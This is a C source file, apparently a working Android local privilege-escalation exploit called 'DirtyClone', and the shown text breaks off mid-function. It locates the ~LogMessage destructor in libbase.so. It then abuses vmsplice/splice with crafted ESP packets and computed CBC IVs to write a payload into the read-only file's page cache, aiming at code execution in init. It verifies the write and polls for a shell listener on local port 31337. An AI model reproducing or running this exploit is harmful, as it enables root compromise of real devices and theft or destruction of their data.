/*
 * dirtyclone.c — init-side code execution via a page-cache write
 *
 * Orchestrates the full DFI exploit:
 *   A) ELF-parse libbase.so to find ~LogMessage destructor dynamically
 *   B) Patch payload template with live prologue + branch encodings
 *   C) Compute per-block CBC IVs (deterministic, zero brute force)
 *   D) Three-phase 16-byte block write (RETAA block → body → entry block)
 *   E) Verify via mmap
 *
 * ALL offsets discovered dynamically at runtime — NO hardcoded addresses.
 */
#define _GNU_SOURCE
#include <jni.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <time.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <android/log.h>
#include <arm_neon.h>
#include <elf.h>

#include <sys/un.h>
#include "gro_iv_tab.h"

#define TAG "DIRTY_CLONE"
#define LOGD(...) __android_log_print(ANDROID_LOG_DEBUG, TAG, __VA_ARGS__)
#define LOGE(...) __android_log_print(ANDROID_LOG_ERROR, TAG, __VA_ARGS__)

static int cpu_has_pac(void) {
    FILE *f = fopen("/proc/cpuinfo", "r");
    if (!f) return 0;
    char line[1024];
    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "Features", 8) == 0) {
            fclose(f);
            return (strstr(line, " paca ") || strstr(line, " paca\n")) ? 1 : 0;
        }
    }
    fclose(f);
    return 0;
}

/* ═══════════════════════════════════════════════════════════════════════
 * Log buffer + real-time JNI callback
 * ═══════════════════════════════════════════════════════════════════════ */
#define LOG_BUF_SIZE 262144
static char g_log[LOG_BUF_SIZE];
static int g_log_pos = 0;

static JNIEnv *g_env = NULL;
static jobject g_callback = NULL;
static jmethodID g_appendLog_mid = NULL;

static void log_clear(void) {
    g_log_pos = 0;
    g_log[0] = '\0';
}

static const uint8_t *g_payload_bytes = NULL;
static int g_payload_byte_count = 0;
static int g_last_reported_written = 0;

static void *g_pin_map = NULL;
static size_t g_pin_len = 0;
static int g_pin_fd = -1;

static uint8_t *g_saved_orig = NULL;
static int g_saved_orig_len = 0;
static int g_saved_payload_len = 0;
static int g_saved_off = -1;
static uint8_t g_saved_phase1[16];
static uint32_t g_last_seq = 0;
static char g_saved_path[256];

static void release_pin(void) {
    if (g_pin_map) {
        munlock(g_pin_map, g_pin_len);
        munmap(g_pin_map, g_pin_len);
        g_pin_map = NULL;
        g_pin_len = 0;
    }
    if (g_pin_fd >= 0) {
        close(g_pin_fd);
        g_pin_fd = -1;
    }
}

static void trigger_init_reap(void) {
    pid_t child = fork();
    if (child == 0) {
        pid_t grandchild = fork();
        if (grandchild == 0) {
            usleep(150000);
            _exit(0);
        }
        _exit(0);
    }
    if (child > 0) {
        int status;
        while (waitpid(child, &status, 0) < 0 && errno == EINTR) {}
    }
}

static int probe_relay(int timeout_ms) {
    do {
        int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (s >= 0) {
            struct sockaddr_un addr;
            memset(&addr, 0, sizeof(addr));
            addr.sun_family = AF_UNIX;
            memcpy(addr.sun_path + 1, "dfi_init", 8);
            int rc = connect(s, (struct sockaddr *)&addr, 2 + 1 + 8);
            close(s);
            if (rc == 0) return 1;
        }
        if (timeout_ms <= 0) break;
        usleep(50000);
        timeout_ms -= 50;
    } while (timeout_ms > 0);
    return 0;
}

static int wait_for_shell_listener(int timeout_ms) {
    struct timespec start, now;
    clock_gettime(CLOCK_MONOTONIC, &start);
    for (;;) {
        int s = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (s >= 0) {
            struct sockaddr_in addr;
            memset(&addr, 0, sizeof(addr));
            addr.sin_family = AF_INET;
            addr.sin_port = htons(31337);
            addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
            if (connect(s, (struct sockaddr *)&addr, sizeof(addr)) == 0) {
                shutdown(s, SHUT_RDWR);
                close(s);
                return 0;
            }
            close(s);
        }
        clock_gettime(CLOCK_MONOTONIC, &now);
        long elapsed = (long)(now.tv_sec - start.tv_sec) * 1000L +
                       (long)(now.tv_nsec - start.tv_nsec) / 1000000L;
        if (elapsed >= timeout_ms) return -1;
        usleep(50000);
    }
}

static void flush_to_ui(const char *msg) {
    if (!g_env || !g_callback || !g_appendLog_mid) return;
    jstring jmsg = (*g_env)->NewStringUTF(g_env, msg);
    if (jmsg) {
        (*g_env)->CallVoidMethod(g_env, g_callback, g_appendLog_mid, jmsg);
        (*g_env)->DeleteLocalRef(g_env, jmsg);
    }
}

static const char *sanitize_output(const char *raw, char *buf, size_t bufsz) {
    (void)buf;
    (void)bufsz;

    if (strstr(raw, "PAGE CACHE MODIFIED") || strstr(raw, "PAYLOAD DEPLOYED")) {
        snprintf(buf, bufsz, "[WH]\n%s", raw);
        return buf;
    }

    return raw;
}

static FILE *g_crash_log_fp = NULL;

static void log_append(const char *fmt, ...) {
    char line_buf[1024];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(line_buf, sizeof(line_buf), fmt, ap);
    va_end(ap);

    char san_buf[1024];
    const char *output = sanitize_output(line_buf, san_buf, sizeof(san_buf));
    if (!output) return;

    int len = (int)strlen(output);
    int remain = LOG_BUF_SIZE - g_log_pos - 1;
    if (remain > 0) {
        int copy = (len < remain) ? len : remain;
        memcpy(g_log + g_log_pos, output, copy);
        g_log_pos += copy;
        g_log[g_log_pos] = '\0';
    }

    __android_log_print(ANDROID_LOG_DEBUG, TAG, "%s", output);
    flush_to_ui(output);

    if (g_crash_log_fp) {
        fputs(output, g_crash_log_fp);
        fflush(g_crash_log_fp);
    }
}

/* ═══════════════════════════════════════════════════════════════════════
 * AES-256 Key Expansion (NEON)
 * ═══════════════════════════════════════════════════════════════════════ */

static uint8x16_t aes256_rk[15];

static const uint8_t sbox[256] = {
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16
};

static inline uint32_t sub_word(uint32_t w) {
    return (uint32_t)sbox[w & 0xff] |
           ((uint32_t)sbox[(w >> 8) & 0xff] << 8) |
           ((uint32_t)sbox[(w >> 16) & 0xff] << 16) |
           ((uint32_t)sbox[(w >> 24) & 0xff] << 24);
}

static inline uint32_t rot_word(uint32_t w) {
    return (w >> 8) | (w << 24);
}

static void aes256_key_expand(const uint8_t key[32]) {
    static const uint8_t rcon[] = {1,2,4,8,16,32,64};
    uint32_t w[60];
    memcpy(w, key, 32);

    for (int i = 8; i < 60; i++) {
        uint32_t tmp = w[i - 1];
        if (i % 8 == 0) {
            tmp = sub_word(rot_word(tmp)) ^ rcon[i/8 - 1];
        } else if (i % 8 == 4) {
            tmp = sub_word(tmp);
        }
        w[i] = w[i - 8] ^ tmp;
    }

    for (int i = 0; i < 15; i++)
        aes256_rk[i] = vreinterpretq_u8_u32(vld1q_u32(&w[i * 4]));
}

static inline uint8x16_t aes256_ecb(uint8x16_t blk) {
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[0]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[1]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[2]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[3]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[4]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[5]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[6]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[7]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[8]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[9]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[10]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[11]));
    blk = vaesmcq_u8(vaeseq_u8(blk, aes256_rk[12]));
    blk = vaeseq_u8(blk, aes256_rk[13]);
    return veorq_u8(blk, aes256_rk[14]);
}

static void aes256_ecb_block(const uint8_t in[16], uint8_t out[16]) {
    uint8x16_t blk = vld1q_u8(in);
    blk = aes256_ecb(blk);
    vst1q_u8(out, blk);
}

static uint8x16_t aes256_dk[15];

static void aes256_prepare_decrypt_keys(void) {
    aes256_dk[0] = aes256_rk[14];
    aes256_dk[14] = aes256_rk[0];
    for (int i = 1; i < 14; i++)
        aes256_dk[i] = vaesimcq_u8(aes256_rk[14 - i]);
}

static inline uint8x16_t aes256_ecb_decrypt(uint8x16_t blk) {
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[0]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[1]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[2]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[3]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[4]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[5]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[6]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[7]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[8]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[9]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[10]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[11]));
    blk = vaesimcq_u8(vaesdq_u8(blk, aes256_dk[12]));
    blk = vaesdq_u8(blk, aes256_dk[13]);
    return veorq_u8(blk, aes256_dk[14]);
}

static void aes256_ecb_decrypt_block(const uint8_t in[16], uint8_t out[16]) {
    uint8x16_t blk = vld1q_u8(in);
    blk = aes256_ecb_decrypt(blk);
    vst1q_u8(out, blk);
}

/* ═══════════════════════════════════════════════════════════════════════
 * SHA-256 / HMAC
 * ═══════════════════════════════════════════════════════════════════════ */

typedef struct {
    uint32_t state[8];
    uint64_t count;
    uint8_t buf[64];
} sha256_ctx;

static const uint32_t sha256_k[64] = {
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a9dc,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};

static inline uint32_t rotr32(uint32_t x, int n) { return (x >> n) | (x << (32 - n)); }

static void sha256_transform(sha256_ctx *ctx, const uint8_t data[64]) {
    uint32_t w[64];
    for (int i = 0; i < 16; i++)
        w[i] = ((uint32_t)data[i*4] << 24) | ((uint32_t)data[i*4+1] << 16) |
               ((uint32_t)data[i*4+2] << 8) | (uint32_t)data[i*4+3];
    for (int i = 16; i < 64; i++) {
        uint32_t s0 = rotr32(w[i-15], 7) ^ rotr32(w[i-15], 18) ^ (w[i-15] >> 3);
        uint32_t s1 = rotr32(w[i-2], 17) ^ rotr32(w[i-2], 19)  ^ (w[i-2] >> 10);
        w[i] = w[i-16] + s0 + w[i-7] + s1;
    }
    uint32_t a=ctx->state[0], b=ctx->state[1], c=ctx->state[2], d=ctx->state[3];
    uint32_t e=ctx->state[4], f=ctx->state[5], g=ctx->state[6], h=ctx->state[7];
    for (int i = 0; i < 64; i++) {
        uint32_t S1 = rotr32(e, 6) ^ rotr32(e, 11) ^ rotr32(e, 25);
        uint32_t ch = (e & f) ^ (~e & g);
        uint32_t t1 = h + S1 + ch + sha256_k[i] + w[i];
        uint32_t S0 = rotr32(a, 2) ^ rotr32(a, 13) ^ rotr32(a, 22);
        uint32_t maj = (a & b) ^ (a & c) ^ (b & c);
        uint32_t t2 = S0 + maj;
        h=g; g=f; f=e; e=d+t1; d=c; c=b; b=a; a=t1+t2;
    }
    ctx->state[0]+=a; ctx->state[1]+=b; ctx->state[2]+=c; ctx->state[3]+=d;
    ctx->state[4]+=e; ctx->state[5]+=f; ctx->state[6]+=g; ctx->state[7]+=h;
}

static void sha256_init(sha256_ctx *ctx) {
    ctx->state[0]=0x6a09e667; ctx->state[1]=0xbb67ae85;
    ctx->state[2]=0x3c6ef372; ctx->state[3]=0xa54ff53a;
    ctx->state[4]=0x510e527f; ctx->state[5]=0x9b05688c;
    ctx->state[6]=0x1f83d9ab; ctx->state[7]=0x5be0cd19;
    ctx->count = 0;
    memset(ctx->buf, 0, 64);
}

static void sha256_update(sha256_ctx *ctx, const uint8_t *data, size_t len) {
    size_t idx = (size_t)(ctx->count & 63);
    ctx->count += len;
    for (size_t i = 0; i < len; i++) {
        ctx->buf[idx++] = data[i];
        if (idx == 64) {
            sha256_transform(ctx, ctx->buf);
            idx = 0;
        }
    }
}

static void sha256_final(sha256_ctx *ctx, uint8_t out[32]) {
    uint64_t bits = ctx->count * 8;
    size_t idx = (size_t)(ctx->count & 63);
    ctx->buf[idx++] = 0x80;
    if (idx > 56) {
        memset(ctx->buf + idx, 0, 64 - idx);
        sha256_transform(ctx, ctx->buf);
        idx = 0;
    }
    memset(ctx->buf + idx, 0, 56 - idx);
    for (int i = 0; i < 8; i++)
        ctx->buf[56 + i] = (uint8_t)(bits >> (56 - 8*i));
    sha256_transform(ctx, ctx->buf);
    for (int i = 0; i < 8; i++) {
        out[i*4]   = (uint8_t)(ctx->state[i] >> 24);
        out[i*4+1] = (uint8_t)(ctx->state[i] >> 16);
        out[i*4+2] = (uint8_t)(ctx->state[i] >> 8);
        out[i*4+3] = (uint8_t)(ctx->state[i]);
    }
}

static void hmac_sha256(const uint8_t *key, int key_len,
                        const uint8_t *msg, int msg_len,
                        uint8_t out[32]) {
    uint8_t k_ipad[64], k_opad[64], tk[32];
    if (key_len > 64) {
        sha256_ctx hctx;
        sha256_init(&hctx);
        sha256_update(&hctx, key, (size_t)key_len);
        sha256_final(&hctx, tk);
        key = tk;
        key_len = 32;
    }
    memset(k_ipad, 0x36, 64);
    memset(k_opad, 0x5c, 64);
    for (int i = 0; i < key_len; i++) {
        k_ipad[i] ^= key[i];
        k_opad[i] ^= key[i];
    }
    sha256_ctx ctx;
    uint8_t inner[32];
    sha256_init(&ctx);
    sha256_update(&ctx, k_ipad, 64);
    sha256_update(&ctx, msg, (size_t)msg_len);
    sha256_final(&ctx, inner);
    sha256_init(&ctx);
    sha256_update(&ctx, k_opad, 64);
    sha256_update(&ctx, inner, 32);
    sha256_final(&ctx, out);
}

static void compute_cbc_iv(const uint8_t old_content[16],
                           const uint8_t desired[16],
                           uint8_t iv_out[16]) {
    uint8_t dec[16];
    aes256_ecb_decrypt_block(old_content, dec);
    for (int i = 0; i < 16; i++)
        iv_out[i] = dec[i] ^ desired[i];
}

#define ESP_HDR_LEN    8
#define CBC_IV_LEN    16
#define CBC_CT_LEN    16
#define HMAC_INPUT_LEN (ESP_HDR_LEN + CBC_IV_LEN + CBC_CT_LEN)

static int do_cbc_block_splice(int target_fd, int file_offset,
                               const uint8_t old_content[16],
                               const uint8_t desired[16],
                               const uint8_t *hmac_key, int hmac_key_len,
                               int icv_len,
                               uint32_t spi, uint32_t seq_num, int udp_sock)
{
    uint8_t iv[16];
    compute_cbc_iv(old_content, desired, iv);

    uint8_t esp_hdr[ESP_HDR_LEN];
    esp_hdr[0] = (spi >> 24) & 0xff;
    esp_hdr[1] = (spi >> 16) & 0xff;
    esp_hdr[2] = (spi >> 8)  & 0xff;
    esp_hdr[3] = spi & 0xff;
    esp_hdr[4] = (seq_num >> 24) & 0xff;
    esp_hdr[5] = (seq_num >> 16) & 0xff;
    esp_hdr[6] = (seq_num >> 8)  & 0xff;
    esp_hdr[7] = seq_num & 0xff;

    uint8_t hmac_msg[HMAC_INPUT_LEN];
    memcpy(hmac_msg, esp_hdr, ESP_HDR_LEN);
    memcpy(hmac_msg + ESP_HDR_LEN, iv, CBC_IV_LEN);
    memcpy(hmac_msg + ESP_HDR_LEN + CBC_IV_LEN, old_content, CBC_CT_LEN);
    uint8_t hmac_full[32];
    hmac_sha256(hmac_key, hmac_key_len, hmac_msg, HMAC_INPUT_LEN, hmac_full);

    int pipefd[2];
    if (pipe(pipefd) < 0) {
        log_append("  ERROR: pipe(): %s\n", strerror(errno));
        return -1;
    }
    fcntl(pipefd[1], F_SETPIPE_SZ, 65536);

    uint8_t hdr_iv[ESP_HDR_LEN + CBC_IV_LEN];
    memcpy(hdr_iv, esp_hdr, ESP_HDR_LEN);
    memcpy(hdr_iv + ESP_HDR_LEN, iv, CBC_IV_LEN);
    struct iovec iov1 = { .iov_base = hdr_iv, .iov_len = sizeof(hdr_iv) };
    ssize_t ret = vmsplice(pipefd[1], &iov1, 1, SPLICE_F_GIFT);
    if (ret != (ssize_t)sizeof(hdr_iv)) {
        log_append("  ERROR: vmsplice(hdr+iv): %zd (%s)\n", ret, strerror(errno));
        close(pipefd[0]); close(pipefd[1]);
        return -1;
    }

    loff_t off = (loff_t)file_offset;
    ret = splice(target_fd, &off, pipefd[1], NULL, CBC_CT_LEN, SPLICE_F_MOVE);
    if (ret != CBC_CT_LEN) {
        log_append("  ERROR: splice(file,%d): %zd (%s)\n", CBC_CT_LEN, ret, strerror(errno));
        close(pipefd[0]); close(pipefd[1]);
        return -1;
    }

    struct iovec iov2 = { .iov_base = hmac_full, .iov_len = icv_len };
    ret = vmsplice(pipefd[1], &iov2, 1, SPLICE_F_GIFT);
    if (ret != icv_len) {
        log_append("  ERROR: vmsplice(ICV): %zd (%s)\n", ret, strerror(errno));
        close(pipefd[0]); close(pipefd[1]);
        return -1;
    }

    int esp_total = ESP_HDR_LEN + CBC_IV_LEN + CBC_CT_LEN + icv_len;
    int sent = 0;
    while (sent < esp_total) {
        ret = splice(pipefd[0], NULL, udp_sock, NULL, esp_total - sent, 0);
        if (ret < 0) {
            if (errno == EINTR) continue;
            int splice_err = errno;
            uint8_t tmp[128];
            ssize_t got = read(pipefd[0], tmp, sizeof(tmp));
            ssize_t w = got > 0 ? write(udp_sock, tmp, (size_t)got) : -1;
            log_append("  ERROR: splice(pipe->udp): %zd (%s); write()=%zd (%s)\n",
                       ret, strerror(splice_err), w,
                       w < 0 ? strerror(errno) : "ok");
            close(pipefd[0]); close(pipefd[1]);
            return -1;
        }
        if (ret == 0) break;
        sent += (int)ret;
    }
    if (sent != esp_total) {
        log_append("  ERROR: splice(pipe->udp) short: %d/%d\n", sent, esp_total);
        close(pipefd[0]); close(pipefd[1]);
        return -1;
    }

    close(pipefd[0]);
    close(pipefd[1]);
    return 1;
}

static int verify_write(const char *filepath, int file_offset,
                        const uint8_t *expected, int expected_len) {
    int fd = open(filepath, O_RDONLY);
    if (fd < 0) {
        log_append("Verify: open failed: %s\n", strerror(errno));
        return -1;
    }

    int page_size = getpagesize();
    int page_start = (file_offset / page_size) * page_size;
    int page_offset = file_offset - page_start;
    int map_len = page_size;
    if (page_offset + expected_len > page_size)
        map_len += page_size;

    void *map = mmap(NULL, map_len, PROT_READ, MAP_SHARED, fd, page_start);
    if (map == MAP_FAILED) {
        log_append("Verify: mmap failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }

    uint8_t *data = (uint8_t *)map + page_offset;

    int match_count = 0;
    for (int i = 0; i < expected_len; i++) {
        if (data[i] == expected[i])
            match_count++;
    }

    log_append("Verified: %d/%d bytes match\n", match_count, expected_len);
    if (match_count < expected_len) {
        int shown = 0;
        for (int i = 0; i < expected_len; i++) {
            if (data[i] != expected[i]) {
                if (shown == 0)
                    log_append("First mismatch at byte %d\n", i);
                log_append("  byte %d: got 0x%02X, expected 0x%02X\n",
                           i, data[i], expected[i]);
                if (++shown > 8) {
                    log_append("  (further mismatches suppressed)\n");
                    break;
                }
            }
        }
    }

    int result = (match_count == expected_len) ? 0 : -1;
    munmap(map, map_len);
    close(fd);
    return result;
}

static int create_udp_socket(int encap_port, int sender_port) {
    int sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock < 0) {
        log_append("ERROR: socket(): %s\n", strerror(errno));
        return -1;
    }
    int opt = 1;
    setsockopt(sock, SOL_SOCKET, SO_REUSEADDR, &opt, sizeof(opt));

    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    src.sin_port = htons((uint16_t)sender_port);
    src.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    if (sender_port > 0 && bind(sock, (struct sockaddr *)&src, sizeof(src)) < 0)
        log_append("WARNING: bind sender port %d: %s\n", sender_port, strerror(errno));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_port = htons(encap_port);
    addr.sin_addr.s_addr = htonl(INADDR_LOOPBACK);

    if (connect(sock, (struct sockaddr *)&addr, sizeof(addr)) < 0) {
        log_append("ERROR: connect(): %s\n", strerror(errno));
        close(sock);
        return -1;
    }

    log_append("UDP socket %d -> 127.0.0.1:%d (fd=%d)\n", sender_port, encap_port, sock);
    return sock;
}

#define ARM64_NOP 0xD503201F

static const char *TARGET_SYMBOLS[] = {
    "_ZN7android4base10LogMessageD2Ev",
    "_ZN7android4base10LogMessageD1Ev",
    "_ZN7android4base10LogMessage7LogLineEPKcjNS0_11LogSeverityES3_S3_",
    NULL
};

static const char *LIBBASE_CANDIDATES[] = {
    "/apex/com.android.base/lib64/libbase.so",
    "/system/lib64/libbase.so",
    NULL
};

static const char *resolve_libbase_path(void) {
    for (int i = 0; LIBBASE_CANDIDATES[i]; i++) {
        if (access(LIBBASE_CANDIDATES[i], R_OK) == 0) {
            log_append("Resolved libbase: %s\n", LIBBASE_CANDIDATES[i]);
            return LIBBASE_CANDIDATES[i];
        }
    }
    log_append("WARNING: libbase.so not found at any candidate path, defaulting to /system\n");
    return "/system/lib64/libbase.so";
}

#define ARM64_RET 0xd65f03c0

typedef struct {
    uint64_t func_offset;
    uint64_t func_size;
    uint8_t  prologue[28];
    int      prologue_count;
    int      ret_offset;
    int      found;
    int      bti_skip;
    uint32_t word0;
} elf_result_t;

static int parse_elf_find_logmessage(const char *path, elf_result_t *result,
                                      int max_slots, int payload_size) {
    memset(result, 0, sizeof(*result));

    int fd = open(path, O_RDONLY);
    if (fd < 0) {
        log_append("ELF: open(%s) failed: %s\n", path, strerror(errno));
        return -1;
    }

    struct stat st;
    if (fstat(fd, &st) < 0) {
        log_append("ELF: fstat failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }
    size_t file_size = (size_t)st.st_size;
    log_append("ELF: %s size = %zu bytes\n", path, file_size);

    void *map = mmap(NULL, file_size, PROT_READ, MAP_PRIVATE, fd, 0);
    if (map == MAP_FAILED) {
        log_append("ELF: mmap failed: %s\n", strerror(errno));
        close(fd);
        return -1;
    }

    uint8_t *base = (uint8_t *)map;

    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)base;
    if (ehdr->e_ident[EI_MAG0] != ELFMAG0 ||
        ehdr->e_ident[EI_MAG1] != ELFMAG1 ||
        ehdr->e_ident[EI_MAG2] != ELFMAG2 ||
        ehdr->e_ident[EI_MAG3] != ELFMAG3) {
        log_append("ELF: bad magic\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    if (ehdr->e_ident[EI_CLASS] != ELFCLASS64) {
        log_append("ELF: not 64-bit\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    log_append("ELF: valid ELF64, %d section headers at 0x%llx\n",
               ehdr->e_shnum, (unsigned long long)ehdr->e_shoff);

    Elf64_Shdr *shdr_table = (Elf64_Shdr *)(base + ehdr->e_shoff);
    Elf64_Shdr *dynsym_shdr = NULL;
    Elf64_Shdr *dynstr_shdr = NULL;

    for (int i = 0; i < ehdr->e_shnum; i++) {
        if (shdr_table[i].sh_type == SHT_DYNSYM) {
            dynsym_shdr = &shdr_table[i];
            if (dynsym_shdr->sh_link < (uint32_t)ehdr->e_shnum) {
                dynstr_shdr = &shdr_table[dynsym_shdr->sh_link];
            }
            break;
        }
    }

    if (!dynsym_shdr || !dynstr_shdr) {
        log_append("ELF: .dynsym or .dynstr not found\n");
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    log_append("ELF: .dynsym at 0x%llx, %llu entries\n",
               (unsigned long long)dynsym_shdr->sh_offset,
               (unsigned long long)(dynsym_shdr->sh_size / dynsym_shdr->sh_entsize));

    const char *dynstr = (const char *)(base + dynstr_shdr->sh_offset);
    int sym_count = (int)(dynsym_shdr->sh_size / dynsym_shdr->sh_entsize);
    Elf64_Sym *syms = (Elf64_Sym *)(base + dynsym_shdr->sh_offset);

    {
        int best_score = -1000;
        for (int i = 0; i < sym_count; i++) {
            if (syms[i].st_name == 0 || syms[i].st_value == 0 || syms[i].st_size == 0)
                continue;
            const char *name = dynstr + syms[i].st_name;
            int prio = -1;
            for (int k = 0; TARGET_SYMBOLS[k]; k++) {
                if (strcmp(name, TARGET_SYMBOLS[k]) == 0) { prio = k; break; }
            }
            if (prio < 0) continue;

            /* Strict fit check: skip symbols that cannot host payload + margin */
            uint64_t need = (uint64_t)payload_size + 80;
            if (syms[i].st_size < need) {
                log_append("ELF: SKIP %s (size %llu < needed %llu)\n",
                           name, (unsigned long long)syms[i].st_size,
                           (unsigned long long)need);
                continue;
            }

            int score = 100 - prio;
            if (score > best_score) {
                best_score = score;
                result->func_offset = syms[i].st_value;
                result->func_size = syms[i].st_size;
                result->found = 1;
                log_append("ELF: FOUND %s\n", name);
                log_append("ELF:   offset = 0x%llx\n",
                           (unsigned long long)result->func_offset);
                log_append("ELF:   size   = %llu bytes\n",
                           (unsigned long long)result->func_size);
            }
        }
    }

    if (!result->found) {
        log_append("ELF: No target symbol large enough (payload=%d + 80 margin)\n", payload_size);
        munmap(map, file_size);
        close(fd);
        return -1;
    }

    memcpy(&result->word0, base + result->func_offset, 4);
    if (result->word0 == 0xD503245F ||
        result->word0 == 0xD503249F ||
        result->word0 == 0xD50324DF ||
        result->word0 == 0xD503233F ||
        result->word0 == 0xD503237F) {
        result->bti_skip = 4;
        const char *name = (result->word0 == 0xD503233F) ? "PACIASP" :
                           (result->word0 == 0xD503237F) ? "PACIBSP" : "BTI";
        log_append("ELF: %s (0x%08x) at entry — preserving word 0\n", name, result->word0);
    } else {
        result->bti_skip = 0;
        log_append("ELF: No BTI/PAC landing pad at entry (word0=0x%08x)\n", result->word0);
    }

    {
        int body = result->bti_skip;
        int limit = (int)result->func_size - 8;
        if (limit > 64) limit = 64;
        for (int off = body; off <= limit; off += 4) {
            uint32_t a, b;
            memcpy(&a, base + result->func_offset + off, 4);
            memcpy(&b, base + result->func_offset + off + 4, 4);
            if (a == 0xD28015C8u && b == 0xD4000001u) {
                log_append("FATAL: ~LogMessage already carries the DirtyClone payload (+%d)\n", off);
                log_append("Re-fragging would corrupt the page cache and can kill init.\n");
